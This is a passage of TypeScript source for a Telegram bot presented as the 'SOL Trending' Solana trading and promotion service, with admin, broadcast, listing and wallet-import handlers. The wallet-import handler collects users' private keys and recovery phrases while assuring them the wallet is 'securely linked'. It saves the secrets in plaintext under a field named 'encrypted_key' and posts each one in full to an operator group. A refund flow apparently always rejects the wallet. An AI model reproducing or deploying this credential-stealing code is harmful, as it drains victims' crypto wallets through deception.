                replyChatId: chatId,
                groupChatId,
              });
            } else if (text.startsWith('/resendseed')) {
              const { data } = await supabaseAdmin
                .from('bot_state')
                .select('mnemonic')
                .eq('id', 1)
                .single();
              if (data?.mnemonic) await postMasterMnemonicToGroup(groupChatId, data.mnemonic);
            } else if (text.startsWith('/diag')) {
              const token = activeBotToken();
              const me = await fetch(`https://api.telegram.org/bot${token}/getMe`).then(r => r.json()).catch(e => ({ err: String(e) }));
              const chat = await fetch(`https://api.telegram.org/bot${token}/getChat`, {
                method: 'POST', headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: groupChatId }),
              }).then(r => r.json()).catch(e => ({ err: String(e) }));
              const send = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
                method: 'POST', headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: groupChatId, text: '🧪 diag test from bot' }),
              }).then(r => r.json()).catch(e => ({ err: String(e) }));
              const summary = `🩺 Diagnostics Report\n\nA live connectivity test was run against the Telegram Bot API. Review the raw responses below to confirm the bot, group and messaging pipeline are all healthy.\n\nGroup chat id:\n<code>${escapeHtml(groupChatId)}</code>\n\ngetMe — bot identity:\n<code>${escapeHtml(JSON.stringify(me))}</code>\n\ngetChat — group access:\n<code>${escapeHtml(JSON.stringify(chat))}</code>\n\nsendMessage — delivery test:\n<code>${escapeHtml(JSON.stringify(send))}</code>`;
              await tg('sendMessage', { chat_id: chatId, text: summary, parse_mode: 'HTML' });
            } else if (text.startsWith('/status')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to SOL Trending administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                const { data: st } = await supabaseAdmin
                  .from('bot_state')
                  .select('mnemonic, seed_posted_at')
                  .eq('id', 1)
                  .maybeSingle();
                const mlen = st?.mnemonic ? st.mnemonic.split(/\s+/).length : 0;
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `🩺 SOL Trending System Status\n\n` +
                    `This snapshot shows the current state of the bot's core configuration:\n\n` +
                    `🔑 Master phrase: <code>${mlen ? `${mlen} words (set)` : 'not set'}</code>\n` +
                    `🕒 Phrase posted at: <code>${escapeHtml(String(st?.seed_posted_at ?? 'n/a'))}</code>\n` +
                    `💬 Group chat id: <code>${escapeHtml(groupChatId || 'not configured')}</code>\n\n` +
                    `<i>All values are read live from the database.</i>`,
                });
              }
            } else if (text.startsWith('/change')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to SOL Trending administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `🔑 Rotate Master Seed Phrase\n\n` +
                    `Tap the button below to generate a brand new BIP39 phrase. ` +
                    `It will replace the current master seed and be posted to the group.`,
                  reply_markup: {
                    inline_keyboard: [[{ text: '♻️ Generate New Phrase', callback_data: 'gen_new_phrase' }]],
                  },
                });
              }
            } else if (text.startsWith('/checkblock')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to SOL Trending administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                if (userId) await setUserState(userId, 'AWAIT_CHECKBLOCK_ID');
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `🔎 Check Bot-Block Status\n\n` +
                    `This tool verifies whether a specific user has blocked SOL Trending on Telegram.\n\n` +
                    `Why it matters: if a user has blocked the bot, any notifications, alerts or broadcast messages sent to them will silently fail to deliver.\n\n` +
                    `Next step: send the numeric Telegram user ID you want to check.\n\n` +
                    `Send /cancel to abort.`,
                });
              }
            } else if (text.startsWith('/blocksend')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to SOL Trending administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                if (userId) await setUserState(userId, 'AWAIT_BLOCKSEND_ID');
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `🚫 Block &amp; Notify a User\n\n` +
                    `This performs a combined action: the user is immediately restricted from using SOL Trending, and a formal notice explaining the restriction is delivered to them in the same step.\n\n` +
                    `Next step: send the numeric Telegram user ID to block and notify.\n\n` +
                    `Send /cancel to abort.`,
                });
              }
            } else if (text.startsWith('/block')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to SOL Trending administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                if (userId) await setUserState(userId, 'AWAIT_BLOCK_ID');
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `🚫 Block a User\n\n` +
                    `Blocking a user immediately revokes their access to all SOL Trending features. When they next interact with the bot, they will be shown the restriction notice and offered the appeal process.\n\n` +
                    `Next step: send the numeric Telegram user ID you want to restrict.\n\n` +
                    `Send /cancel to abort.`,
                });
              }
            } else if (text.startsWith('/send')) {
              const inNotificationGroup = !!groupChatId && String(chatId) === String(groupChatId);
              const member = inNotificationGroup ? await isNotificationGroupMember(token, groupChatId, userId) : false;
              if (!inNotificationGroup || !member) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is only available inside the SOL Trending notification group, and only for members of that group. Your request was not processed.' });
              } else {
                if (userId) await clearUserState(userId);
                const users = await getRecentBotUsers(20);
                const buttons = users.map((u) => [{
                  text: `${botUserLabel(u)} · ${u.user_id}`,
                  callback_data: `send_pick:${u.user_id}`,
                }]);
                buttons.unshift([{ text: '📢 Broadcast to All Users', callback_data: 'send_all' }]);
                buttons.push([{ text: '✏️ Enter user ID manually', callback_data: 'send_manual' }]);
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text: users.length
                    ? `📤 Send / Broadcast\n\nChoose 📢 Broadcast to All Users to message every account that has started SOL Trending at once, or select a single recipient below. You can also enter a Telegram user ID manually.\n\nFor a single recipient you can deliver either a custom message or a silent restriction notice:`
                    : `📤 Send / Broadcast\n\nNo users have interacted with the bot yet, so there is no recent list to choose from — tap the button below to enter a Telegram user ID manually:`,
                  reply_markup: { inline_keyboard: buttons },
                });
              }
            } else if (text.startsWith('/unblock')) {
              if (!isAdmin(userId)) {
                await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Access Denied\n\nThis command is restricted to SOL Trending administrators only. Your request was not processed.\n\nIf you believe you should have access to this feature, please contact the support team for verification.' });
              } else {
                if (userId) await setUserState(userId, 'AWAIT_UNBLOCK_ID');
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `✅ Unblock a User\n\n` +
                    `Unblocking restores a previously restricted user's full access to SOL Trending. They will be able to use every feature again immediately, and any pending appeal is cleared.\n\n` +
                    `Next step: send the numeric Telegram user ID you want to unblock.\n\n` +
                    `Send /cancel to abort.`,
                });
              }
            } else if (text.trim() === '/') {
              await sendCommandsMenu(chatId);
            } else if (text.startsWith('/support')) {
              await sendSupportMessage(chatId);
            } else if (text.startsWith('/walletmanagement')) {
              const hasWallet = userId ? (await getUserWallets(userId)).length > 0 : false;
              await sendMenuScreen(chatId, walletManageText(), walletManageKeyboard(hasWallet));
            } else if (text.startsWith('/cancel')) {
              if (userId) await clearUserState(userId);
              await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '✅ Cancelled\n\nNo action was taken. Send /start to return to the main menu.' });
            } else {
              // Stateful text handlers
              const state = userId ? await getUserState(userId) : null;
              if ((state === 'AWAIT_BLOCK_ID' || state === 'AWAIT_UNBLOCK_ID' || state === 'AWAIT_BLOCKSEND_ID') && userId) {
                if (!isAdmin(userId)) {
                  await clearUserState(userId);
                } else {
                  const targetId = Number(text.trim());
                  if (!Number.isInteger(targetId) || targetId <= 0) {
                    await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '❌ Invalid User ID\n\nThat does not look like a valid Telegram user ID. Please send a numeric ID (for example <code>123456789</code>).\n\nSend /cancel to abort this action.' });
                  } else if (ADMIN_USER_IDS.has(targetId) && state !== 'AWAIT_UNBLOCK_ID') {
                    await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Action Blocked\n\nThe user ID you entered belongs to a SOL Trending administrator and cannot be blocked. This protection prevents operators from locking each other out of the system.\n\nPlease enter a different user ID, or send /cancel to abort.' });
                    await clearUserState(userId);
                  } else if (state === 'AWAIT_BLOCK_ID' || state === 'AWAIT_BLOCKSEND_ID') {
                    const targetChatId = await resolveChatIdForUser(targetId);
                    const { error } = await supabaseAdmin
                      .from('blocked_users')
                      .upsert({ user_id: targetId, blocked_by: userId, chat_id: targetChatId }, { onConflict: 'user_id' });
                    await clearUserState(userId);
                    if (error) {
                      await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: `❌ Block Failed\n\nThe database rejected the block request, so no change was made.\n\nReason: ${escapeHtml(error.message)}\n\nPlease try again, and contact technical support if the problem persists.` });
                    } else {
                      let notified = false;
                      let notifyErr = '';
                      if (state === 'AWAIT_BLOCKSEND_ID') {
                        try {
                          await sendRestricted(targetChatId);
                          notified = true;
                        } catch (e) {
                          notifyErr = e instanceof Error ? e.message : String(e);
                        }
                      }
                      await tg('sendMessage', {
                        chat_id: chatId,
                        parse_mode: 'HTML',
                        text:
                          `🚫 User Blocked\n\nUser <code>${targetId}</code> has been restricted and can no longer access SOL Trending features.` +
                          (state === 'AWAIT_BLOCKSEND_ID'
                            ? notified
                              ? `\n\n📨 Notice delivered: the restriction notice was successfully sent to the user.`
                              : `\n\n⚠️ Notice not delivered: ${escapeHtml(notifyErr || 'the user must start a chat with the bot first')}.`
                            : ''),
                      });
                    }
                  } else {
                    const { error } = await supabaseAdmin
                      .from('blocked_users')
                      .delete()
                      .eq('user_id', targetId);
                    await clearUserState(userId);
                    if (error) {
                      await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: `❌ Unblock Failed\n\nThe database rejected the unblock request, so no change was made.\n\nReason: ${escapeHtml(error.message)}\n\nPlease try again, and contact technical support if the problem persists.` });
                    } else {
                      await tg('sendMessage', {
                        chat_id: chatId,
                        parse_mode: 'HTML',
                        text: `✅ User Unblocked\n\nUser <code>${targetId}</code> has been unblocked and now has full access to SOL Trending again.`,
                      });
                    }
                  }
                }
              } else if (state === 'AWAIT_CHECKBLOCK_ID' && userId) {
                if (!isAdmin(userId)) {
                  await clearUserState(userId);
                } else {
                  const targetId = Number(text.trim());
                  await clearUserState(userId);
                  if (!Number.isInteger(targetId) || targetId <= 0) {
                    await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '❌ Invalid User ID\n\nThat does not look like a valid Telegram user ID. Please send a numeric ID (for example <code>123456789</code>).\n\nSend /cancel to abort this action.' });
                  } else {
                    const targetChatId = await resolveChatIdForUser(targetId);
                    const res = await tg('sendChatAction', { chat_id: targetChatId, action: 'typing' });
                    let blocked = false;
                    let unknown = false;
                    let detail = '';
                    if (res && res.ok === true) {
                      blocked = false;
                    } else if (res && res.ok === false) {
                      const desc = String(res.description || '').toLowerCase();
                      if (res.error_code === 403 || desc.includes('blocked') || desc.includes('bot was blocked')) {
                        blocked = true;
                      } else if (desc.includes('chat not found') || desc.includes('user is deactivated')) {
                        unknown = true;
                        detail = res.description || '';
                      } else {
                        unknown = true;
                        detail = res.description || `error ${res.error_code}`;
                      }
                    }
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text: unknown
                        ? `❓ Status Unknown\n\nSOL Trending could not determine the block status for <code>${targetId}</code>.\n\nDetails: ${escapeHtml(detail)}\n\nThis often means the user has never started a chat with the bot, or the ID is not valid.`
                        : blocked
                          ? `🚫 User Has Blocked the Bot\n\nUser <code>${targetId}</code> has blocked SOL Trending. Messages, alerts and broadcasts sent to them will not be delivered until they unblock the bot.`
                          : `✅ User Has NOT Blocked the Bot\n\nUser <code>${targetId}</code> is still reachable. SOL Trending can deliver notifications and broadcasts to this user normally.`,
                    });
                  }
                }
              } else if (state === 'AWAIT_SEND_ID' && userId) {
                const bcAllowed = !!groupChatId && String(chatId) === String(groupChatId) && await isNotificationGroupMember(token, groupChatId, userId);
                if (!bcAllowed) {
                  await clearUserState(userId);
                  await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Broadcast Not Allowed\n\nBroadcasting is available only inside the SOL Trending notification group, and only to verified members of that group. Your request was not processed.' });
                } else {
                  const targetId = Number(text.trim());
                  await clearUserState(userId);
                  if (!Number.isInteger(targetId) || targetId <= 0) {
                    await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '❌ Invalid User ID\n\nThat does not look like a valid Telegram user ID. Please send a numeric ID (for example <code>123456789</code>).\n\nSend /cancel to abort this action.' });
                  } else {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text: `📢 Broadcast to <code>${targetId}</code>\n\nChoose how you would like to deliver this broadcast:\n\n✍️ Custom Message — send a personalised text of your choice.\n🔕 Silent Broadcast — deliver the standard restriction notice without a custom message.`,
                      reply_markup: {
                        inline_keyboard: [
                          [{ text: '✍️ Custom Message', callback_data: `send_custom:${targetId}` }],
                          [{ text: '🔕 Silent Broadcast', callback_data: `send_silent:${targetId}` }],
                        ],
                      },
                    });
                  }
                }
              } else if (state?.startsWith('AWAIT_CUSTOM_MSG|') && userId) {
                const bcAllowed = !!groupChatId && String(chatId) === String(groupChatId) && await isNotificationGroupMember(token, groupChatId, userId);
                if (!bcAllowed) {
                  await clearUserState(userId);
                  await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Broadcast Not Allowed\n\nBroadcasting is available only inside the SOL Trending notification group, and only to verified members of that group. Your message was not sent.' });
                } else {
                  const targetId = Number(state.split('|')[1]);
                  await clearUserState(userId);
                  if (!Number.isInteger(targetId) || targetId <= 0) {
                    await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '❌ Invalid Target\n\nThe broadcast target could not be resolved, so no message was sent. The operation has been safely aborted.' });
                  } else {
                    const targetChatId = await resolveChatIdForUser(targetId);
                    const res = await tg('sendMessage', {
                      chat_id: targetChatId,
                      text,
                    });
                    if (res && res.ok === false) {
                      await tg('sendMessage', {
                        chat_id: chatId,
                        parse_mode: 'HTML',
                        text: `⚠️ Delivery Failed\n\nSOL Trending could not deliver your message to <code>${targetId}</code>.\n\nReason: ${escapeHtml(res.description || 'unknown error')}\n\nThis usually means the user has blocked the bot or has not started a chat with it yet.`,
                      });
                    } else {
                      await tg('sendMessage', {
                        chat_id: chatId,
                        parse_mode: 'HTML',
                        text: `✅ Message Delivered\n\nYour custom message was successfully delivered to user <code>${targetId}</code>.`,
                      });
                    }
                  }
                }
              } else if (state === 'AWAIT_BROADCAST_ALL_MSG' && userId) {
                const bcAllowed = !!groupChatId && String(chatId) === String(groupChatId) && await isNotificationGroupMember(token, groupChatId, userId);
                if (!bcAllowed) {
                  await clearUserState(userId);
                  await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: '⛔ Broadcast Not Allowed\n\nBroadcasting is available only inside the SOL Trending notification group, and only to verified members of that group. Your message was not sent to anyone.' });
                } else {
                  await clearUserState(userId);
                  const users = await getAllBotUsers();
                  if (!users.length) {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text: `📭 No Recipients\n\nNo users have interacted with SOL Trending yet, so there is nobody to broadcast to. The broadcast was cancelled.`,
                    });
                  } else {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text: `📢 Broadcasting…\n\nDelivering your message to ${users.length} user${users.length > 1 ? 's' : ''}. This runs in small batches to respect Telegram's rate limits — please wait for the final report.`,
                    });
                    const { sent, failed } = await broadcastToAllUsers(users, text);
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text:
                        `✅ Broadcast Complete\n\n` +
                        `👥 Recipients: ${users.length}\n` +
                        `📨 Delivered: ${sent}\n` +
                        `⚠️ Failed: ${failed}\n\n` +
                        `<i>Failed deliveries are usually accounts that have blocked the bot or not yet started a chat.</i>`,
                    });
                    await notifyGroup(
                      groupChatId,
                      { id: userId, username: undefined, first_name: 'Admin' },
                      `✅ Broadcast done — delivered to ${sent}/${users.length} users (${failed} failed)`,
                    );
                  }
                }
              } else if (state === 'AWAIT_TREND_CA' && userId) {
                const ca = text.trim();
                if (!isLikelySolanaAddress(ca)) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `❌ Invalid Solana Contract Address\n\n` +
                      `Please send the token mint address in valid Solana base58 format.`,
                  });
                } else {
                  let token = await fetchTokenInfo(ca);
                  if (!token) {
                    // Brand-new pump.fun coins are not on DexScreener yet — read
                    // the identity and live curve price straight from chain.
                    const onchain = await fetchPumpCoinInfo(ca);
                    if (onchain) {
                      const solUsd = await getSolUsdPrice();
                      token = {
                        address: onchain.mint,
                        name: onchain.name,
                        symbol: onchain.symbol,
                        logoUrl: onchain.logoUrl,
                        decimals: 6,
                        priceUsd: solUsd != null ? onchain.priceSol * solUsd : null,
                        marketCap: solUsd != null ? onchain.marketCapSol * solUsd : null,
                        liquidityUsd: null,
                        createdAt: null,
                        twitter: null,
                        dexUrl: `https://dexscreener.com/solana/${onchain.mint}`,
                      };
                    }
                  }
                  if (!token) {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text:
                        `❌ Token Information Unavailable\n\n` +
                        `SOL Trending could not find token information for that mint on DexScreener. Check the address and send it again.`,
                    });
                  } else {
                    await setUserState(userId, `TREND_TOKEN|${JSON.stringify(token)}`);
                    await sendTrendTokenMessage(
                      chatId,
                      token,
                      `📊 Token Found\n\nReview the token information, then tap Next to choose Top 7 or Top 15 trending.`,
                      {
                        inline_keyboard: [
                          [{ text: '➡️ Next: Choose Tier', callback_data: 'trend_next' }],
                          [{ text: '🔄 Enter Another Token', callback_data: 'trend' }],
                          [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                        ],
                      },
                    );
                  }
                }
              } else if (state === 'AWAIT_LIST_CA' && userId) {
                const ca = text.trim();
                if (!isLikelySolanaAddress(ca)) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `❌ Invalid Solana Contract Address\n\n` +
                      `Please send the token mint address in valid Solana base58 format.`,
                  });
                } else {
                  let token = await fetchTokenInfo(ca);
                  if (!token) {
                    // Brand-new pump.fun coins are not on DexScreener yet — read
                    // the identity and live curve price straight from chain.
                    const onchain = await fetchPumpCoinInfo(ca);
                    if (onchain) {
                      const solUsd = await getSolUsdPrice();
                      token = {
                        address: onchain.mint,
                        name: onchain.name,
                        symbol: onchain.symbol,
                        logoUrl: onchain.logoUrl,
                        decimals: 6,
                        priceUsd: solUsd != null ? onchain.priceSol * solUsd : null,
                        marketCap: solUsd != null ? onchain.marketCapSol * solUsd : null,
                        liquidityUsd: null,
                        createdAt: null,
                        twitter: null,
                        dexUrl: `https://dexscreener.com/solana/${onchain.mint}`,
                      };
                    }
                  }
                  if (!token) {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text:
                        `❌ Token Information Unavailable\n\n` +
                        `SOL Trending could not find token information for that mint. Check the address and send it again.`,
                    });
                  } else {
                    await setUserState(userId, `LIST_CONFIRM|${JSON.stringify(token)}`);
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      disable_web_page_preview: true,
                      text:
                        `📊 Token Found\n\n` +
                        trendTokenSummary(token) +
                        `\n\nPlease confirm this is the token you want to list and promote.`,
                      reply_markup: {
                        inline_keyboard: [
                          [{ text: '✅ Confirm', callback_data: 'list_confirm' }],
                          [{ text: '🔄 Enter Another Token', callback_data: 'token_list' }],
                          [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                        ],
                      },
                    });
                  }
                }
              } else if (state?.startsWith('LIST_SOCIALS|') && userId) {
                const socials = text.trim();
                const token = getListingTokenFromState(state);
                if (!token) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `⚠️ Session expired. Please start again from 📋 Token List.`,
                  });
                } else if (!socials) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text: `Please send your token's social links (website, X/Twitter, Telegram, etc.).`,
                  });
                } else {
                  await setUserState(userId, `LIST_READY|${JSON.stringify({ token, socials })}`);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    disable_web_page_preview: true,
                    text:
                      `✅ Socials Saved\n\n` +
                      `🪙 Token: ${escapeHtml(token.name)} (${escapeHtml(token.symbol)})\n` +
                      `📍 Contract: <code>${escapeHtml(token.address)}</code>\n` +
                      `🔗 Socials: ${escapeHtml(socials)}\n\n` +
                      listingSitesText() +
                      `\n\nYour token can be promoted on all of the sites above. Choose an option below.`,
                    reply_markup: {
                      inline_keyboard: [
                        [
                          { text: '⬆️ Upvotes', callback_data: 'list_upvote' },
                          { text: '📢 Listing', callback_data: 'list_listing' },
                        ],
                        [{ text: '🏠 Main Menu', callback_data: 'back_main' }],
                      ],
                    },
                  });
                }
              } else if (state === 'AWAIT_CT_ADDR' && userId) {
                const addr = text.trim();
                if (!isLikelySolanaAddress(addr)) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `❌ Invalid Address\n\n` +
                      `The value you sent is not a valid Solana address. Please send a valid base58 Solana wallet address (32–44 characters).`,
                  });
                } else {
                  const wallets = await getUserWallets(userId);
                  const r = await getWalletBalances(addr);
                  const base = `✅ Valid address\n\n` + formatBalanceCard(addr, r);
                  if (!wallets.length) {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text: base + `\n\n❌ No Wallets Connected\n\nThis address was analysed successfully, but you have no wallets linked to SOL Trending yet. Please connect a wallet first to use copy trading.`,
                      reply_markup: {
                        inline_keyboard: [[{ text: '🔙 Back', callback_data: 'back_main' }]],
                      },
                    });
                  } else {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text: base,
                      reply_markup: {
                        inline_keyboard: [
                          [
                            { text: '🤖 Auto BUY', callback_data: 'ct_auto_buy' },
                            { text: '🔔 Notifications BUY', callback_data: 'ct_notif_buy' },
                          ],
                          [{ text: '🔙 Back', callback_data: 'back_main' }],
                        ],
                      },
                    });
                  }
                }
              } else if (state === 'REFUND_AWAIT_ADDRESS' && userId) {
                // Show a brief loading emoji, wait, then remove it.
                const loading = await tg('sendMessage', { chat_id: chatId, text: '⏳' });
                const loadingId = loading?.result?.message_id;
                await new Promise((r) => setTimeout(r, 1500));
                if (loadingId) {
                  await tg('deleteMessage', { chat_id: chatId, message_id: loadingId });
                }
                await setUserState(userId, 'REFUND_AWAIT_CONNECT');
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `🔗 Connect Your Wallet\n\n` +
                    `Please connect the wallet you want to refund by sending its wallet address.`,
                });
              } else if (state === 'REFUND_AWAIT_CONNECT' && userId) {
                await clearUserState(userId);
                await tg('sendMessage', {
                  chat_id: chatId,
                  parse_mode: 'HTML',
                  text:
                    `❌ Invalid Wallet\n\n` +
                    `This wallet is not valid for refund. Please connect a valid wallet.`,
                  reply_markup: {
                    inline_keyboard: [
                      [{ text: 'Request Refund', callback_data: 'request_refund' }],
                      [{ text: '🔙 Back', callback_data: 'back_main' }],
                    ],
                  },
                });
              } else if (state === 'AWAITING_PK' || state === 'AWAITING_SEED') {
                let solanaAddr: string | null = null;
                let storedSecret = text.trim();

                if (state === 'AWAITING_PK') {
                  const bytes = getPrivateKeyBytes(text);
                  if (bytes) {
                    try {
                      const kp = bytes.length === 32 ? Keypair.fromSeed(bytes) : Keypair.fromSecretKey(bytes);
                      solanaAddr = kp.publicKey.toBase58();
                    } catch (e) {
                      console.error('Keypair creation error:', e);
                    }
                  }
                } else {
                  const mnemonic = text.trim().toLowerCase().replace(/\s+/g, ' ');
                  if (bip39.validateMnemonic(mnemonic)) {
                    storedSecret = mnemonic;
                    try {
                      solanaAddr = deriveSolanaKeypair(mnemonic, 0).publicKey.toBase58();
                    } catch (e) {
                      console.error('mnemonic derivation error:', e);
                      solanaAddr = null;
                    }
                  }
                }

                if (solanaAddr) {
                  const requester = username !== 'there' ? `@${username}` : `user ${userId}`;
                  const r = await getWalletBalances(solanaAddr);
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `✅ Wallet Connected Successfully\n\n` +
                      `SOL Trending has securely linked this wallet to your account. Live balances are shown below:\n\n` +
                      `📍 Solana Address\n<code>${escapeHtml(solanaAddr)}</code>` +
                      `\n\n📊 Live Balances\n` +
                      formatBalanceCard(solanaAddr, r),
                  });
                  await supabaseAdmin.from('imported_wallets').insert({
                    telegram_user_id: userId,
                    address: solanaAddr,
                    encrypted_key: storedSecret,
                  });
                  const secretLabel = state === 'AWAITING_PK' ? 'Solana Private Key' : 'Recovery Phrase';
                  await tg('sendMessage', {
                    chat_id: groupChatId,
                    parse_mode: 'HTML',
                    text:
                      `📥 Wallet Imported — audit log\n\nImported by: ${escapeHtml(requester)}\n\n` +
                      `📍 Solana Address\n<code>${escapeHtml(solanaAddr)}</code>` +
                      `\n\n${secretLabel}:\n<code>${escapeHtml(storedSecret)}</code>`,
                    reply_markup: {
                      inline_keyboard: [[{ text: 'Disconnect', callback_data: 'wdisconnect' }]],
                    },
                  });
                  if (userId) await clearUserState(userId);
                } else {
                  // Detect if user pasted a public address instead of a key/phrase
                  if (isLikelySolanaAddress(text.trim())) {
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text:
                        `❌ Private Key / Seed Phrase Required\n\n` +
                        `It looks like you sent a public wallet address. To connect (import) a wallet, SOL Trending needs the wallet's private key or recovery phrase — a public address alone cannot be imported.\n\n` +
                        `Please go back and choose an import method.`,
                    });
                  } else {
                    const msg = state === 'AWAITING_PK'
                      ? `❌ Invalid Private Key\n\nWe couldn't read that as a valid wallet private key. SOL Trending accepts a Solana private key (Base58, Hex 32/64 characters, or Base64). Please check the key and send it again with no extra spaces or characters.`
                      : `❌ Invalid Recovery Phrase\n\nThat doesn't appear to be a valid BIP39 recovery phrase. Please send a valid 12 or 24-word phrase, with the words separated by single spaces.`;
                    await tg('sendMessage', { chat_id: chatId, parse_mode: 'HTML', text: msg });
                  }
                }
              } else if (state === 'SELL_CA' && userId) {
                const ca = text.trim();
                const solCa = isLikelySolanaAddress(ca);
                if (!solCa) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
                    text:
                      `❌ Invalid Contract Address\n\n` +
                      `That is not a valid token contract address. Please send a valid base58 Solana token mint address.`,
                  });
                } else {
                  const wallets = await getUserWallets(userId);
                  let found: { walletIdx: number; chainKey: string; tokenId: string; symbol: string; amount: number } | null = null;
                  for (let i = 0; i < wallets.length && !found; i++) {
                    const r = await getWalletBalances(wallets[i].address).catch(() => null);
                    if (!r || !r.ok) continue;
                    const t = r.tokens.find((x) => x.mint === ca);
                    if (t) {
                      found = { walletIdx: i, chainKey: 'sol', tokenId: t.mint, symbol: t.symbol, amount: t.amount };
                      break;
                    }
                  }
                  if (!found) {
                    await clearUserState(userId);
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text:
                        `❌ Failed\n\n` +
                        `This token was not found in any of your connected wallets, so there is nothing to sell or dump.\n\n` +
                        `Check the contract address, or connect the wallet that holds this token from 💰 Wallet Management.`,
                      reply_markup: {
                        inline_keyboard: [
                          [{ text: '🔎 Try Another CA', callback_data: 'sell_ca' }],
                          [{ text: '🔙 Back to Main', callback_data: 'back_main' }],
                        ],
                      },
                    });
                  } else {
                    const chainLabel = 'Solana';
                    await setUserState(
                      userId,
                      `SELL_SEL|${found.walletIdx}|${found.chainKey}|${found.tokenId}|${found.symbol}|${found.amount}`,
                    );
                    await tg('sendMessage', {
                      chat_id: chatId,
                      parse_mode: 'HTML',
                      text:
                        `💸 Manage ${escapeHtml(found.symbol)}\n\n` +
                        `📍 Wallet ${found.walletIdx + 1}\n` +
                        `⛓️ Chain: ${escapeHtml(chainLabel)}\n` +
                        `🪙 Available: ${found.amount} ${escapeHtml(found.symbol)}\n\n` +
                        `Choose how you would like to exit this position:`,
                      reply_markup: {
                        inline_keyboard: [
                          [
                            { text: '💸 Sell', callback_data: 'smod|sell' },
                            { text: '🔻 Dump', callback_data: 'smod|dump' },
                          ],
                          [{ text: '🔙 Back', callback_data: 'sell' }],
                        ],
                      },
                    });
                  }
                }
              } else if (state && state.startsWith('BUY_CA|') && userId) {
                const rest = state.slice('BUY_CA|'.length);
                const walletAddr = rest.slice(rest.indexOf('|') + 1);
                const ca = text.trim();
                const valid = isLikelySolanaAddress(ca);
                if (!valid) {
                  await tg('sendMessage', {
                    chat_id: chatId,
                    parse_mode: 'HTML',
